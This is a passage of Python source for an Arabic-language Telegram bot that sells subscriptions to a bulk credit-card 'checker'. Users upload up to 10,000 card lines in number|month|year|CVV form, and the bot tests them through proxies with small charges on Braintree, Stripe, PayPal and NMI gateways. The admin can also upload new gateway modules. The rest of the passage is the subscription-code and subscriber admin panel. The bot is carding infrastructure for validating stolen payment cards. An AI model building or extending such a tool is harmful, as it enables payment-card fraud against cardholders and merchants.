            max_cards = 10000; gateway_name = "Braintree $1 Charge 💸"
        elif gateway_type == 'st2':
            max_cards = 10000; gateway_name = "Stripe $2 Charge 💸"
        elif gateway_type == 'bt_612':
            max_cards = 10000; gateway_name = "Braintree PayPal"
        elif gateway_type == 'pp':
            max_cards = 500; gateway_name = "PayPal $7 Charge 💸"
        else:
            max_cards = 10000; checker_class = BraintreeChecker; gateway_name = "Braintree Auth"
        
        if len(cards_to_check) > max_cards:
            bot.send_message(call.message.chat.id, f"⚠️ {len(cards_to_check)} cards. Only first {max_cards} will be processed.")
            cards_to_check = cards_to_check[:max_cards]
        
        if is_user_busy(user_id):
            old_checker = active_checkers[user_id]
            if hasattr(old_checker, 'is_running') and not old_checker.is_running:
                del active_checkers[user_id]
            elif hasattr(old_checker, 'is_stopped') and old_checker.is_stopped():
                del active_checkers[user_id]
            else:
                bot.send_message(call.message.chat.id, "❌ لديك عملية فحص نشطة بالفعل.")
                return
        
        if gateway_type not in ('globalyo', 'bt_612'):
            if not require_proxies_or_warn(call.message.chat.id, user_id):
                bot.answer_callback_query(call.id, "محتاج بروكسيات أولاً")
                return
        
        if gateway_type == 'smag':
            checker = StripeChecker(bot, user_id, call.message, gateway_func=mejorstripe_mag, gateway_key='stripe_magazine')
        elif gateway_type == 'authnet':
            checker = BraintreeChecker(bot, user_id, call.message, gateway_func=nmi_charge, gateway_key='authnet')
        elif gateway_type == 'bt':
            checker = BraintreeChecker(bot, user_id, call.message, gateway_func=braintree_1usd_check, gateway_key='braintree_1usd')
        elif gateway_type == 'st2':
            checker = BraintreeChecker(bot, user_id, call.message, gateway_func=stripe_2usd_check, gateway_key='stripe_2usd')
        elif gateway_type == 'bt_612':
            checker = BraintreeChecker(bot, user_id, call.message, gateway_func=bc_612_check, gateway_key='bt_612')
        elif gateway_type == 'pp':
            checker = BraintreeChecker(bot, user_id, call.message, gateway_func=paypal_7usd_check, gateway_key='paypal_7usd')
        else:
            checker = checker_class(bot, user_id, call.message)
        
        register_checker(user_id, checker)
        
        total_lines = len([l for l in file_content.splitlines() if l.strip()])
        rejected_count = total_lines - len(cards_to_check)
        
        if rejected_count > 0:
            bot.send_message(call.message.chat.id, premium_emoji(f"⚠️ {rejected_count} بطاقة مرفوضة Luhn. سيتم فحص {len(cards_to_check)}.\n\nبدء الفحص عبر {gateway_name}..."))
        else:
            bot.send_message(call.message.chat.id, f"تم استلام {len(cards_to_check)} بطاقة. بدء الفحص عبر {gateway_name}...")
        
        thread = threading.Thread(target=checker.run, args=(cards_to_check,))
        thread.daemon = True
        thread.start()
        bot.answer_callback_query(call.id, "تم بدء الفحص")
        
    except Exception as e:
        err_str = str(e).lower()
        if "query is too old" in err_str or "query id is invalid" in err_str:
            logging.info("[callback] ignored stale gateway_choice")
            return
        logging.error(f"Error in handle_gateway_choice: {e}")
        try:
            bot.send_message(call.message.chat.id, f"⚠️ Error: {e}")
        except:
            pass
@bot.callback_query_handler(func=lambda call: call.data == "add_gateway")
def add_gateway_prompt(call):
    if call.from_user.id == admin_id:
        try:
            msg = bot.send_message(
                admin_id,
                "➕ **إضافة بوابة جديدة**\n\n"
                "الرجاء رفع ملف Python (`.py`) يحتوي على دالة `charge_gateway` تقبل وسيطاً واحداً هو نص البطاقة (مثل `'4111111111111111|12|2025|123'`) وتعيد قاموساً بنفس تنسيق بوابات mejor Charge (يحتوي على `status`, `message`, `result_type`, `card_info`).\n"
                "سيتم إضافتها إلى سلسلة الفحص تلقائياً.",
                parse_mode="Markdown"
            )
            bot.answer_callback_query(call.id)
        except Exception as e:
            logging.error(f"Error in add_gateway_prompt: {e}")
            bot.answer_callback_query(call.id, "حدث خطأ!")


# ==================== Admin panel handlers ====================

@bot.callback_query_handler(func=lambda call: call.data == "generate_subscription_codes")
def generate_subscription_codes_prompt(call):
    if call.from_user.id == admin_id:
        try:
            if admin_id not in admin_panel_state:
                admin_panel_state[admin_id] = {}
            admin_panel_state[admin_id]["generate_codes_context"] = {
                "original_message_id": call.message.message_id,
                "chat_id": call.message.chat.id
            }
            prompt_text = (
                "🔑 *إنشاء أكواد اشتراك*\n\n"
                "الرجاء إدخال المدة وعدد الأكواد بالصيغة التالية:\n"
                "`أيام,ساعات,دقائق,عدد_الأكواد`\n"
                "مثال: `7,0,0,10` (10 أكواد اشتراك لمدة 7 أيام)\n"
                "مثال: `0,24,0,5` (5 أكواد اشتراك لمدة 24 ساعة)\n"
                "مثال: `0,0,30,1` (كود اشتراك واحد لمدة 30 دقيقة)"
            )
            reply_prompt_msg = bot.send_message(
                admin_id, prompt_text,
                reply_markup=types.ForceReply(selective=True),
                parse_mode="Markdown"
            )
            admin_panel_state[admin_id]["generate_codes_context"]["reply_prompt_message_id"] = reply_prompt_msg.message_id
            bot.answer_callback_query(call.id)
        except Exception as e:
            logging.error(f"Error in generate_subscription_codes_prompt: {e}")
            bot.answer_callback_query(call.id, "حدث خطأ أثناء تجهيز إنشاء الأكواد!")

@bot.message_handler(func=lambda message:
    message.from_user.id == admin_id and
    message.reply_to_message and
    str(message.reply_to_message.from_user.id) == str(bot.get_me().id) and
    admin_panel_state.get(admin_id, {}).get("generate_codes_context", {}).get("reply_prompt_message_id") == message.reply_to_message.message_id
)
def handle_generate_codes_input(message):
    if message.from_user.id == admin_id:
        context = admin_panel_state.get(admin_id, {}).get("generate_codes_context")
        if not context:
            bot.reply_to(message, "خطأ: لم يتم العثور على سياق إنشاء الأكواد.")
            return

        # Delete the prompt message ("أدخل المدة وعدد الأكواد...")
        try:
            prompt_id = context.get("reply_prompt_message_id")
            if prompt_id:
                bot.delete_message(admin_id, prompt_id)
        except Exception:
            pass

        try:
            parts_str = message.text.split(",")
            parts = []
            for part in parts_str:
                try:
                    parts.append(int(part.strip()))
                except ValueError:
                    raise ValueError("Invalid number format in input.")
            if len(parts) == 4:
                days, hours, minutes, count = parts
                if days < 0 or hours < 0 or minutes < 0 or count <= 0:
                     raise ValueError("Duration and count must be positive numbers.")
                if count > 100:
                    bot.reply_to(message, "⚠️ يمكنك إنشاء 100 كود كحد أقصى في المرة الواحدة. سيتم إنشاء 100 كود فقط.")
                    count = 100
            else:
                raise ValueError("Invalid format. Use: days,hours,minutes,count.")
            bot.reply_to(message, f"⏳ جاري إنشاء {count} كود اشتراك لمدة {days} يوم, {hours} ساعة, و {minutes} دقيقة...")
            generated_codes = []
            for i in range(count):
                code = generate_unique_code(length=8)
                if store_subscription_code(code, days, hours, minutes):
                    generated_codes.append(code)
                else:
                    bot.send_message(admin_id, f"⚠️ فشل إنشاء أو تخزين الكود {code}. قد يكون مكرراً بشكل نادر.")
                    logging.error(f"Failed to store code {code} after generation attempt.")
            if generated_codes:
                codes_text = "🔑 *الأكواد التي تم إنشاؤها:*\n\n" + "\n".join(generated_codes)
                codes_msg = bot.send_message(admin_id, codes_text, parse_mode="Markdown")
                confirm_msg = bot.send_message(admin_id, f"✅ تم إنشاء وحفظ {len(generated_codes)} كود بنجاح في قاعدة البيانات.")
                # Auto-delete after 60 seconds
                def _cleanup_codes(m1, m2):
                    time.sleep(60)
                    try:
                        bot.delete_message(admin_id, m1.message_id)
                    except Exception:
                        pass
                    try:
                        bot.delete_message(admin_id, m2.message_id)
                    except Exception:
                        pass
                threading.Thread(target=_cleanup_codes, args=(codes_msg, confirm_msg), daemon=True).start()
            else:
                err_msg = bot.send_message(admin_id, "❌ فشل إنشاء أي كود.")
                def _cleanup_err(m):
                    time.sleep(30)
                    try:
                        bot.delete_message(admin_id, m.message_id)
                    except Exception:
                        pass
                threading.Thread(target=_cleanup_err, args=(err_msg,), daemon=True).start()
        except (ValueError, IndexError) as e:
            logging.error(f"Invalid code generation input from admin {admin_id}: {message.text} - {e}")
            bot.reply_to(message, premium_emoji("❌ صيغة الإدخال غير صحيحة! استخدم: `أيام,ساعات,دقائق,عدد_الأكواد` (مثال: `7,0,0,10`)."))
        except Exception as e:
            logging.error(f"Error during code generation for admin {admin_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ حدث خطأ أثناء إنشاء الأكواد!"))
        finally:
            if admin_id in admin_panel_state and "generate_codes_context" in admin_panel_state[admin_id]:
                del admin_panel_state[admin_id]["generate_codes_context"]
            back_msg = bot.send_message(admin_id, premium_emoji("يمكنك العودة للوحة الرئيسية."))
            def _cleanup_back(m):
                time.sleep(15)
                try:
                    bot.delete_message(admin_id, m.message_id)
                except Exception:
                    pass
            threading.Thread(target=_cleanup_back, args=(back_msg,), daemon=True).start()   

@bot.callback_query_handler(func=lambda call: call.data == "show_statistics")
def show_statistics(call):
    if call.from_user.id == admin_id:
        try:
            conn = sqlite3.connect('subscriptions.db')
            cursor = conn.cursor()
            cursor.execute('SELECT COUNT(*) FROM subscriptions WHERE expiry_time_mejor IS NOT NULL AND expiry_time_mejor > datetime("now")')
            mejor_sub_count = cursor.fetchone()[0]
            cursor.execute('SELECT COUNT(*) FROM start_users')
            start_count = cursor.fetchone()[0]
            cursor.execute('SELECT COUNT(*) FROM subscription_codes WHERE is_redeemed = 0')
            unused_codes = cursor.fetchone()[0]
            conn.close()
            if admin_id not in admin_panel_state or admin_panel_state[admin_id].get("message_id") != call.message.message_id:
                admin_panel_state[admin_id] = {"page": 1, "message_id": call.message.message_id, "chat_id": call.message.chat.id}
            bot.answer_callback_query(call.id)
            bot.edit_message_text(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                text=f"📊 <b>إحصائيات البوت</b> 📊\n\n"
                     f"✅ عدد المستخدمين الذين ضغطوا /start: {start_count}\n"
                     f"👤 عدد المشتركين الحاليين في بوابة mejor: {mejor_sub_count}\n"
                     f"💳 عدد أكواد الاشتراك الغير مستخدمة: {unused_codes}\n\n",
                parse_mode="HTML",
                reply_markup=types.InlineKeyboardMarkup().add(
                    types.InlineKeyboardButton("🔙 رجوع للوحة الرئيسية", callback_data="refresh_admin")
                )
            )
        except Exception as e:
            logging.error(f"Error showing statistics: {e}")
            bot.answer_callback_query(call.id, "حدث خطأ أثناء عرض الإحصائيات!")

@bot.callback_query_handler(func=lambda call: call.data == "list_subscribers")
def list_subscribers_callback(call):
    if call.from_user.id == admin_id:
        try:
            conn = sqlite3.connect('subscriptions.db')
            cursor = conn.cursor()
            cursor.execute('SELECT user_id, expiry_time_mejor FROM subscriptions')
            all_subscriptions = cursor.fetchall()
            conn.close()
            subscribers_list = [(user_id, expiry_mejor) for user_id, expiry_mejor in all_subscriptions if expiry_mejor]
            subscribers_list.sort(key=lambda x: datetime.strptime(x[1], '%Y-%m-%d %H:%M:%S.%f') if '.' in x[1] else datetime.strptime(x[1], '%Y-%m-%d %H:%M:%S'), reverse=True)
            admin_panel_state[admin_id] = {
                "page": 1,
                "message_id": call.message.message_id,
                "chat_id": call.message.chat.id,
                "subscribers": subscribers_list,
                "last_call_id": call.id
            }
            if not subscribers_list:
                bot.answer_callback_query(call.id, "لا يوجد مشتركين حالياً!")
                bot.edit_message_text(
                    chat_id=call.message.chat.id,
                    message_id=call.message.message_id,
                    text="👥 *قائمة المشتركين* 👥\n\nلا يوجد مشتركين حالياً!",
                    parse_mode="Markdown",
                    reply_markup=types.InlineKeyboardMarkup().add(
                        types.InlineKeyboardButton("🔙 رجوع للوحة الرئيسية", callback_data="refresh_admin")
                    )
                )
                return
            show_subscribers_page(call.message, 1)
            bot.answer_callback_query(call.id)
        except Exception as e:
            logging.error(f"Error listing subscribers: {e}")
            bot.answer_callback_query(call.id, "حدث خطأ أثناء جلب المشتركين!")

def show_subscribers_page(message_to_edit, page):
    if admin_id not in admin_panel_state or "subscribers" not in admin_panel_state[admin_id]:
        try:
            bot.edit_message_text("حدث خطأ. الرجاء استخدام أمر /admin مرة أخرى.", message_to_edit.chat.id, message_to_edit.message_id)
        except:
             pass
        return
    subscribers = admin_panel_state[admin_id]["subscribers"]
    items_per_page = 5
    total_subscribers = len(subscribers)
    total_pages = (total_subscribers + items_per_page - 1) // items_per_page if total_subscribers > 0 else 1
    if page < 1:
        page = 1
    elif page > total_pages:
        page = total_pages if total_pages > 0 else 1
    admin_panel_state[admin_id]["page"] = page
    start_idx = (page - 1) * items_per_page
    end_idx = start_idx + items_per_page
    page_subscribers = subscribers[start_idx:end_idx]
    markup = types.InlineKeyboardMarkup(row_width=1)
    if not page_subscribers and total_subscribers > 0 and page > 1:
         logging.warning(f"Page {page} is empty for user {admin_id}. Going back to page {page - 1}")
         show_subscribers_page(message_to_edit, page - 1)
         return
    elif not page_subscribers and total_subscribers == 0:
         list_text = "👥 *قائمة المشتركين* 👥\n\nلا يوجد مشتركين حالياً!"
    else:
        list_text = "👥 *قائمة المشتركين - بوابة mejor* 👥\n\n"
        list_text += "🟢 = اشتراك فعال\n"
        list_text += "🔴 = اشتراك منتهي\n"
        list_text += "⚡ = يفحص حالياً\n"
        list_text += "😴 = غير فعال حالياً\n\n"
        list_text += "اختر مشترك للتحكم:"
        for user_id, expiry_time_str in page_subscribers:
            status_emoji = "🟢"
            try:
                expiry_dt = datetime.strptime(expiry_time_str, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time_str else datetime.strptime(expiry_time_str, '%Y-%m-%d %H:%M:%S')
            except ValueError:
                 expiry_dt = datetime.now() - timedelta(seconds=1)
                 logging.error(f"Could not parse expiry time format for user {user_id}: {expiry_time_str}")
            time_left = expiry_dt - datetime.now()
            if time_left.total_seconds() <= 0:
                status_emoji = "🔴"
                time_display = "منتهي الصلاحية"
            else:
                days_left = time_left.days
                hours_left = time_left.seconds // 3600
                mins_left = (time_left.seconds % 3600) // 60
                time_display = f"{days_left} ي, {hours_left} س, {mins_left} د"
            scan_status_emoji = "⚡" if user_id in active_checkers else "😴"
            btn_text = f"{scan_status_emoji} {status_emoji} ID: {user_id} ({time_display})"
            markup.add(types.InlineKeyboardButton(btn_text, callback_data=f"subscriber_{user_id}"))
    nav_buttons = []
    if page > 1:
        nav_buttons.append(types.InlineKeyboardButton("⬅️ السابق", callback_data=f"sub_page_{page-1}"))
    if total_subscribers > 0:
        nav_buttons.append(types.InlineKeyboardButton(f"{page}/{total_pages}", callback_data="_none_ignore_page"))
    if page < total_pages:
        nav_buttons.append(types.InlineKeyboardButton("التالي ➡️", callback_data=f"sub_page_{page+1}"))
    if nav_buttons:
        markup.row(*nav_buttons)
    markup.add(types.InlineKeyboardButton("🔙 رجوع للوحة الرئيسية", callback_data="refresh_admin"))
    try:
        bot.edit_message_text(
            chat_id=message_to_edit.chat.id,
            message_id=message_to_edit.message_id,
            text=list_text,
            reply_markup=markup,
            parse_mode="Markdown"
        )
    except Exception as e:
        logging.warning(f"Failed to edit message for subscriber page {page}: {e}")
        try:
            bot.send_message(
                message_to_edit.chat.id,
                 list_text,
                reply_markup=markup,
                parse_mode="Markdown"
            )
        except Exception as e_send:
             logging.error(f"Failed to send new subscriber page message as fallback: {e_send}")

@bot.callback_query_handler(func=lambda call: call.data.startswith("sub_page_"))
def handle_subscriber_pages(call):
    if call.from_user.id == admin_id:
        try:
            page = int(call.data.split("_")[2])
            if admin_id not in admin_panel_state:
                 logging.error(f"Admin state not found for {admin_id} on sub_page callback.")
                 bot.answer_callback_query(call.id, "خطأ في الحالة. الرجاء استخدام /admin مرة أخرى.")
                 return
            admin_panel_state[admin_id]["page"] = page
            admin_panel_state[admin_id]["message_id"] = call.message.message_id
            admin_panel_state[admin_id]["chat_id"] = call.message.chat.id
            show_subscribers_page(call.message, page)
            bot.answer_callback_query(call.id)
        except (IndexError, ValueError) as e:
             logging.error(f"Error parsing sub_page callback data: {e}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
        except Exception as e:
             logging.error(f"Error handling subscriber pages: {e}")
             bot.answer_callback_query(call.id, "حدث خطأ أثناء التنقل بين الصفحات.")

@bot.callback_query_handler(func=lambda call: call.data.startswith("subscriber_"))
def handle_subscriber_selection(call):
    if call.from_user.id == admin_id:
        try:
            user_id = int(call.data.split("_")[1])
            if admin_id not in admin_panel_state:
                 logging.error(f"Admin state not found for {admin_id} on subscriber_ selection.")
                 bot.answer_callback_query(call.id, "خطأ في الحالة. الرجاء استخدام /admin مرة أخرى.")
                 return
            admin_panel_state[admin_id]['current_selected_sub'] = user_id
            admin_panel_state[admin_id]["message_id"] = call.message.message_id
            admin_panel_state[admin_id]["chat_id"] = call.message.chat.id
            expiry_time = get_subscription(user_id)
            if not expiry_time:
                bot.answer_callback_query(call.id, "المشترك لم يعد موجوداً أو انتهى اشتراكه وتم حذفه.")
                conn = sqlite3.connect('subscriptions.db')
                cursor = conn.cursor()
                cursor.execute('SELECT user_id, expiry_time_mejor FROM subscriptions')
                all_subscriptions = cursor.fetchall()
                conn.close()
                subscribers_list = [(user_id_db, expiry_mejor) for user_id_db, expiry_mejor in all_subscriptions if expiry_mejor]
                admin_panel_state[admin_id]["subscribers"] = subscribers_list
                show_subscribers_page(call.message, admin_panel_state[admin_id].get("page", 1))
                return
            try:
                expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            except ValueError:
                 expiry_dt = datetime.now() - timedelta(seconds=1)
                 logging.error(f"Could not parse expiry time for selected user {user_id}: {expiry_time}")
            time_left = expiry_dt - datetime.now()
            status_text = "✅ مفعل"
            if time_left.total_seconds() <= 0:
                days_left, hours_left, mins_left = 0,0,0
                status_text = "⚠️ منتهي الصلاحية"
            else:
                days_left = time_left.days
                hours_left = time_left.seconds // 3600
                mins_left = (time_left.seconds % 3600) // 60
            scan_status_text = "يفحص حالياً ⚡" if user_id in active_checkers else "غير فعال حالياً 😴"
            markup = types.InlineKeyboardMarkup(row_width=2)
            markup.add(
                types.InlineKeyboardButton("➕ إضافة وقت", callback_data=f"add_time_{user_id}", style="success"),
                types.InlineKeyboardButton("➖ خصم وقت", callback_data=f"remove_time_{user_id}", style="danger")
            )
            markup.add(
                types.InlineKeyboardButton("🗑️ حذف المشترك", callback_data=f"delete_sub_{user_id}", style="danger"),
                types.InlineKeyboardButton("✉️ مراسلته", callback_data=f"message_sub_{user_id}", style="primary")
            )
            markup.add(
                types.InlineKeyboardButton("رجوع للقائمة", callback_data="back_to_subs_list", style="primary", icon_custom_emoji_id="5974235702701853774"),
                types.InlineKeyboardButton("الرئيسية", callback_data="refresh_admin", style="danger", icon_custom_emoji_id="6267019543051244106")
            )
            try:
                bot.edit_message_text(
                    chat_id=call.message.chat.id,
                    message_id=call.message.message_id,
                    text=f"👤 <b>تحكم في المشترك - بوابة mejor</b> 👤\n\n"
                         f"🆔: <code>{user_id}</code>\n"
                         f"📜 حالة الاشتراك: {status_text}\n"
                         f"⚡ حالة الفحص: {scan_status_text}\n"
                         f"⏳ الوقت المتبقي: {days_left} يوم و {hours_left} ساعة و {mins_left} دقيقة\n\n"
                         f"اختر الإجراء المطلوب:",
                    reply_markup=markup,
                    parse_mode="HTML"
                )
                bot.answer_callback_query(call.id)
            except Exception as e:
                logging.warning(f"Failed to edit subscriber selection message for user {user_id}: {e}")
                bot.answer_callback_query(call.id, "خطأ في عرض تفاصيل المشترك.")
        except (IndexError, ValueError) as e:
             logging.error(f"Error parsing subscriber selection callback data: {e}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
        except Exception as e:
             logging.error(f"Error handling subscriber selection: {e}")
             bot.answer_callback_query(call.id, "حدث خطأ أثناء معالجة طلب المشترك.")

@bot.callback_query_handler(func=lambda call: call.data == "back_to_subs_list")
def back_to_subs_list_handler(call):
    if call.from_user.id == admin_id:
        if admin_id in admin_panel_state:
             admin_panel_state[admin_id]["message_id"] = call.message.message_id
             admin_panel_state[admin_id]["chat_id"] = call.message.chat.id
             conn = sqlite3.connect('subscriptions.db')
             cursor = conn.cursor()
             cursor.execute('SELECT user_id, expiry_time_mejor FROM subscriptions')
             all_subscriptions = cursor.fetchall()
             conn.close()
             subscribers_list = [(user_id_db, expiry_mejor) for user_id_db, expiry_mejor in all_subscriptions if expiry_mejor]
             admin_panel_state[admin_id]["subscribers"] = subscribers_list
        current_page = admin_panel_state.get(admin_id, {}).get("page", 1)
        show_subscribers_page(call.message, current_page)
        bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data.startswith(("add_time_", "remove_time_")))
def modify_subscription_time_prompt(call):
    if call.from_user.id == admin_id:
        try:
            action = call.data.split("_")[0]
            user_id_to_modify = int(call.data.split("_")[2])
            prompt_text = (f"➕ لإضافة وقت للمستخدم <code>{user_id_to_modify}</code>, الرجاء إدخال الوقت بالصيغة:\n" if action == "add" else
                           f"➖ لخصم وقت من المستخدم <code>{user_id_to_modify}</code>, الرجاء إدخال الوقت بالصيغة:\n")
            prompt_text += "<b>أيام,ساعات,دقائق</b>\nمثال: <code>1,2,30</code> (يوم وساعتين و30 دقيقة).\n"
            if action == "remove":
                prompt_text += "⚠️ القيم المدخلة سيتم خصمها من الوقت المتبقي."
            admin_panel_state[admin_id]["time_modification_context"] = {
                "action": action,
                "user_id": user_id_to_modify,
                "original_message_id": call.message.message_id,
                "chat_id": call.message.chat.id
            }
            reply_prompt_msg = bot.send_message(
                admin_id, prompt_text,
                reply_markup=types.ForceReply(selective=True),
                parse_mode="HTML"
            )
            admin_panel_state[admin_id]["time_modification_context"]["reply_prompt_message_id"] = reply_prompt_msg.message_id
            bot.answer_callback_query(call.id)
        except (IndexError, ValueError) as e:
             logging.error(f"Error parsing modify_subscription_time_prompt callback data: {e}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
        except Exception as e:
             logging.error(f"Error in modify_subscription_time_prompt: {e}")
             bot.answer_callback_query(call.id, "حدث خطأ أثناء تجهيز تعديل الوقت.")

@bot.message_handler(func=lambda message: 
    message.from_user.id == admin_id and
    message.reply_to_message and
    str(message.reply_to_message.from_user.id) == str(bot.get_me().id) and
    admin_panel_state.get(admin_id, {}).get("time_modification_context", {}).get("reply_prompt_message_id") == message.reply_to_message.message_id
)
def handle_time_modification_input(message):
    if message.from_user.id == admin_id:
        context = admin_panel_state.get(admin_id, {}).get("time_modification_context")
        if not context:
            bot.reply_to(message, "خطأ: لم يتم العثور على سياق تعديل الوقت.")
            return
        user_id = context["user_id"]
        action = context["action"]
        try:
            d, h, m = 0, 0, 0
            parts_str = message.text.split(",")
            parts = []
            for part in parts_str:
                try:
                    parts.append(int(part.strip()))
                except ValueError:
                    raise ValueError("Invalid number format in time.")
            if len(parts) == 3:
                d, h, m = parts[0], parts[1], parts[2]
            elif len(parts) == 2:
                h, m = parts[0], parts[1]
                d = 0
            elif len(parts) == 1:
                d = parts[0]
                h, m = 0, 0
            else:
                raise ValueError("Invalid format. Use: days,hours,minutes.")
            time_delta = timedelta(days=d, hours=h, minutes=m)
            if action == "remove":
                 time_delta = -time_delta
            current_expiry = get_subscription(user_id)
            if action == "remove" and not current_expiry:
                 bot.reply_to(message, premium_emoji(f"❌ المستخدم <code>{user_id}</code> ليس لديه اشتراك لخصم الوقت منه."))
                 if admin_id in admin_panel_state and "time_modification_context" in admin_panel_state[admin_id]:
                    del admin_panel_state[admin_id]["time_modification_context"]
                 return
            try:
                if not add_subscription(user_id, time_delta):
                    bot.reply_to(message, premium_emoji("❌ Failed to modify subscription time."))
                    return
            except Exception as e_add_sub:
                 logging.error(f"Error calling add_subscription for user {user_id} with delta {time_delta}: {e_add_sub}")
                 bot.reply_to(message, premium_emoji("❌ حدث خطأ أثناء تحديث وقت الاشتراك للمستخدم."))
                 return
            new_expiry_str = get_subscription(user_id)
            if new_expiry_str:
                 try:
                    new_expiry_dt = datetime.strptime(new_expiry_str, '%Y-%m-%d %H:%M:%S.%f') if '.' in new_expiry_str else datetime.strptime(new_expiry_str, '%Y-%m-%d %H:%M:%S')
                 except ValueError:
                      new_expiry_dt = datetime.now() - timedelta(seconds=1)
            else:
                 bot.reply_to(message, premium_emoji(f"✅ تم تعديل الوقت بنجاح للمستخدم <code>{user_id}</code>. لكن يبدو أنه لا يملك اشتراك حالياً."))
                 if admin_id in admin_panel_state and "time_modification_context" in admin_panel_state[admin_id]:
                    del admin_panel_state[admin_id]["time_modification_context"]
                 return
            time_left = new_expiry_dt - datetime.now()
            total_seconds_left = time_left.total_seconds()
            if total_seconds_left > 0:
                days_left = time_left.days
                seconds_after_days = total_seconds_left - (days_left * 86400)
                hours_left = int(seconds_after_days // 3600)
                mins_left = int((seconds_after_days % 3600) // 60)
                time_display = f"{days_left} يوم و {hours_left} ساعة و {mins_left} دقيقة"
            else:
                 abs_time_left = abs(time_left)
                 days_past = abs_time_left.days
                 seconds_past_after_days = abs_time_left.total_seconds() - (days_past * 86400)
                 hours_past = int(seconds_past_after_days // 3600)
                 mins_past = int((seconds_past_after_days % 3600) // 60)
                 time_display = f"-{days_past} يوم و {hours_past} ساعة و {mins_past} دقيقة (منتهي الصلاحية)"
            action_verb = "إضافة" if action == "add" else "خصم"
            bot.reply_to(
                message,
                premium_emoji(f"✅ تم {action_verb} الوقت بنجاح للمستخدم <code>{user_id}</code>!\n\n"
                f"⏳ الوقت الجديد المتبقي: {time_display}\n"
                f"📅 تاريخ الانتهاء الجديد: {new_expiry_dt.strftime('%Y-%m-%d %H:%M:%S')}")
            )
            try:
                bot.send_message(
                    user_id,
                    f"📢 إشعار من الأدمن:\n"
                    f"تم تعديل وقت اشتراكك في بوابة mejor. الوقت الجديد المتبقي: {time_display}"
                )
            except Exception as e_notify:
                logging.info(f"Could not notify user {user_id} about time change: {e_notify}")
            if "time_modification_context" in admin_panel_state[admin_id]:
                 del admin_panel_state[admin_id]["time_modification_context"]
            conn = sqlite3.connect('subscriptions.db')
            cursor = conn.cursor()
            cursor.execute('SELECT user_id, expiry_time_mejor FROM subscriptions')
            all_subscriptions = cursor.fetchall()
            conn.close()
            subscribers_list = [(user_id_db, expiry_mejor) for user_id_db, expiry_mejor in all_subscriptions if expiry_mejor]
            if admin_id in admin_panel_state:
                 admin_panel_state[admin_id]["subscribers"] = subscribers_list
            bot.send_message(admin_id, "يمكنك العودة لقائمة المشتركين باستخدام /admin")
        except (ValueError, IndexError) as e:
            logging.error(f"Invalid time format from admin {admin_id}: {message.text} - {e}")
            bot.reply_to(message, premium_emoji("❌ صيغة الوقت غير صحيحة! استخدم: أيام,ساعات,دقائق (مثال: <code>1,2,30</code> أو <code>0,5,0</code>)."), parse_mode="HTML")
        except Exception as e:
            logging.error(f"Error modifying subscription time for {user_id} by admin {admin_id}: {e}")
            bot.reply_to(message, premium_emoji("❌ حدث خطأ أثناء تعديل وقت الاشتراك!"))
        finally:
            if "time_modification_context" in admin_panel_state[admin_id]:
                 del admin_panel_state[admin_id]["time_modification_context"]

@bot.callback_query_handler(func=lambda call: call.data.startswith("delete_sub_"))
def delete_subscriber_prompt(call):
    if call.from_user.id == admin_id:
        try:
            user_id_to_delete = int(call.data.split("_")[2])
            if admin_id not in admin_panel_state:
                 logging.error(f"Admin state not found for {admin_id} on delete_sub prompt.")
                 bot.answer_callback_query(call.id, "خطأ في الحالة. الرجاء استخدام /admin مرة أخرى.")
                 return
            admin_panel_state[admin_id]["delete_context"] = {
                 "user_id": user_id_to_delete,
                 "original_message_id": call.message.message_id,
                 "chat_id": call.message.chat.id
            }
            markup = types.InlineKeyboardMarkup()
            markup.add(
                types.InlineKeyboardButton("✅ تأكيد الحذف", callback_data=f"confirm_delete_{user_id_to_delete}"),
                types.InlineKeyboardButton("❌ إلغاء", callback_data=f"subscriber_{user_id_to_delete}")
            )
            bot.edit_message_text(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                text=f"⚠️ *تأكيد حذف المشترك* ⚠️\n\n"
                     f"هل أنت متأكد من حذف المستخدم <code>{user_id_to_delete}</code>؟\n"
                     f"سيتم إيقاف اشتراكه فوراً ولن يتمكن من استخدام البوت.",
                reply_markup=markup,
                parse_mode="HTML"
            )
            bot.answer_callback_query(call.id)
        except (IndexError, ValueError) as e:
             logging.error(f"Error parsing delete_sub callback data: {e}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
        except Exception as e:
             logging.error(f"Error in delete_subscriber_prompt: {e}")
             bot.answer_callback_query(call.id, "حدث خطأ أثناء تجهيز حذف المشترك.")

@bot.callback_query_handler(func=lambda call: call.data.startswith("confirm_delete_"))
def confirm_delete_subscriber_action(call):
    if call.from_user.id == admin_id:
        try:
            user_id_to_delete = int(call.data.split("_")[2])
            if user_id_to_delete in active_checkers:
                active_checkers[user_id_to_delete].stop()
            remove_subscription(user_id_to_delete)
            bot.answer_callback_query(call.id, f"✅ تم حذف المستخدم {user_id_to_delete} بنجاح")
            try:
                bot.send_message(
                    user_id_to_delete,
                    "📢 إشعار من الأدمن: تم إيقاف اشتراكك في البوت من قبل الأدمن.\n"
                    "للاستفسار، رجاء التواصل مع الدعم: WTF_Ughh"
                )
            except Exception as e:
                logging.info(f"Could not notify user {user_id_to_delete} about deletion: {e}")
            if admin_id in admin_panel_state and "delete_context" in admin_panel_state[admin_id]:
                 del admin_panel_state[admin_id]["delete_context"]
            conn = sqlite3.connect('subscriptions.db')
            cursor = conn.cursor()
            cursor.execute('SELECT user_id, expiry_time_mejor FROM subscriptions')
            all_subscriptions = cursor.fetchall()
            conn.close()
            subscribers_list = [(user_id_db, expiry_mejor) for user_id_db, expiry_mejor in all_subscriptions if expiry_mejor]
            if admin_id in admin_panel_state:
                 admin_panel_state[admin_id]["subscribers"] = subscribers_list
                 admin_panel_state[admin_id]["message_id"] = call.message.message_id
                 admin_panel_state[admin_id]["chat_id"] = call.message.chat.id
            current_page = admin_panel_state.get(admin_id, {}).get("page", 1)
            show_subscribers_page(call.message, current_page)
        except (IndexError, ValueError) as e:
             logging.error(f"Error parsing confirm_delete callback data: {e}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
        except Exception as e:
